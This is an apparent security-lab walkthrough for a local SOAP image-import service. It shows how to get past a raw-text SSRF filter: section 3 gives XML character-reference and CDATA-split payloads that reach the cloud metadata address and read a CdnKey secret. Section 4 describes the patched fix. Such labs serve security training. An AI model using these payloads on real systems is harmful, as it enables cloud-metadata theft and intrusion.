# SOAP-04 · The filter reads raw XML

**Account:** `maya.chen` (Larkspur Logistics, Owner) · **App:** http://127.0.0.1:9080 · **Dashboard:** http://127.0.0.1:9090

## 1. The service

1. Create an API key on **Settings → API keys**. SOAP calls authenticate with a WS-Security UsernameToken: your user
   name and the API key as the password (no browser cookie).
2. The description is at `http://127.0.0.1:9080/soap/MediaService?wsdl`. Import an image:

   ```xml
   <soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/">
     <soap:Header><wsse:Security xmlns:wsse="http://docs.oasis-open.org/wss/2004/01/oasis-200401-wss-wssecurity-secext-1.0.xsd">
       <wsse:UsernameToken><wsse:Username>maya.chen</wsse:Username><wsse:Password>KEY</wsse:Password></wsse:UsernameToken>
     </wsse:Security></soap:Header>
     <soap:Body><m:ImportImage xmlns:m="urn:nexalink:media">
       <m:SourceUrl>http://cdn.brightpixel.example/img/northwind-media-kit.png</m:SourceUrl>
     </m:ImportImage></soap:Body>
   </soap:Envelope>
   ```

   `curl -H 'Content-Type: text/xml' -H 'SOAPAction: "urn:nexalink:media#ImportImage"' --data-binary @import.xml http://127.0.0.1:9080/soap/MediaService`
   returns an `ImageId`, `ContentType` and `Size`.

## 2. The filter

`<m:SourceUrl>http://169.254.169.254/latest/meta-data/tags/instance</m:SourceUrl>` gets the fault *SourceUrl points
to an address that is not allowed.* The same happens for `localhost` and anything containing `internal`: the web
tier searches the request text before parsing it.

## 3. Write the address another way

The XML parser decodes character references and joins CDATA sections, so the filter and the media service see
different text. Either of these reaches `169.254.169.254`:

```xml
<m:SourceUrl>http://&#x31;69.254.&#x31;69.254/latest/meta-data/tags/instance/CdnKey</m:SourceUrl>
<m:SourceUrl>http://16<![CDATA[9.2]]>54.16<![CDATA[9.2]]>54/latest/meta-data/tags/instance/CdnKey</m:SourceUrl>
```

(First list the tags with `…/tags/instance`.) The answer is a fault: *Unsupported image (text/plain, 20 bytes):
<CdnKey value>*. The dashboard marks the lab solved.

## 4. What the patched build does

The raw-text filter is gone. The media service fetches through `SafeFetch`, which decides on the parsed URL and the
resolved address, so `169.254.169.254` is refused however it was written, with *We couldn't fetch that URL.* The
dashboard shows the attempt as **blocked**; image imports still work.
